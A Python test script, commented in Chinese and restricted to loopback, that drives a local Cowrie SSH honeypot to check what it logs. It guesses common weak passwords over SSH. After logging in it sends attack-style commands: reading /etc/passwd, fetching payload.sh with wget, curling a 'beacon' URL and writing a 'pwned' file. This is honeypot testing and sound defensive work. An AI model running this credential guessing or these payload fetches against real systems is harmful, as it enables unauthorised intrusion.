#!/usr/bin/env python3
"""T-20261224-005 · Cowrie 蜜罐本地触发脚本（只连 127.0.0.1:2222）。

做两件事：
1. 用几组常见弱口令尝试 SSH 登录（root/123456 会被 Cowrie 默认 userdb 拒绝；
   其余在默认 userdb 下"成功"）。
2. 登录成功后用交互 shell 发几条侦察/下载/写文件命令，看 Cowrie 记录了什么。

用法: /tmp/honeypot-venv/cowrie/bin/python 01_ssh_probe.py [--port 2222]
"""
import argparse
import sys
import time

import paramiko

CREDS = [
    ("root", "123456"),
    ("admin", "admin"),
    ("root", "toor"),
    ("oracle", "oracle"),
    ("test", "test"),
]

SHELL_CMDS = [
    "whoami",
    "uname -a",
    "id",
    "ls -la",
    "cat /etc/passwd",
    "wget http://127.0.0.1:9999/payload.sh",
    "curl http://127.0.0.1:9999/beacon",
    "echo pwned > /tmp/owned.txt",
    "exit",
]


def try_login(host, port, user, password):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(
            host,
            port=port,
            username=user,
            password=password,
            timeout=6,
            banner_timeout=6,
            auth_timeout=6,
            allow_agent=False,
            look_for_keys=False,
        )
        return c
    except paramiko.AuthenticationException as e:
        print(f"[LOGIN FAILED] {user}/{password}: {type(e).__name__}: {e}")
        return None
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] {user}/{password}: {type(e).__name__}: {e}")
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=2222)
    args = ap.parse_args()
    if args.host not in ("127.0.0.1", "localhost", "::1"):
        sys.exit("refuse: this script only talks to loopback")

    client = None
    for user, password in CREDS:
        print(f"--- trying {user}/{password} ---")
        c = try_login(args.host, args.port, user, password)
        if c is not None:
            print(f"[LOGIN OK ] {user}/{password}")
            # 拿服务端 banner
            t = c.get_transport()
            if t is not None and t.remote_version:
                print(f"[BANNER] {t.remote_version}")
            shell = c.invoke_shell(width=120, height=40)
            time.sleep(1.0)
            out = b""
            for cmd in SHELL_CMDS:
                print(f"[SHELL >] {cmd}")
                shell.send(cmd + "\n")
                time.sleep(1.2)
                while shell.recv_ready():
                    out += shell.recv(65535)
            time.sleep(0.5)
            while shell.recv_ready():
                out += shell.recv(65535)
            text = out.decode("utf-8", "replace")
            print("[SHELL OUTPUT]")
            print(text[:3000])
            client = c
            break
        time.sleep(0.3)
    if client:
        client.close()
    print("--- probe done ---")


if __name__ == "__main__":
    main()
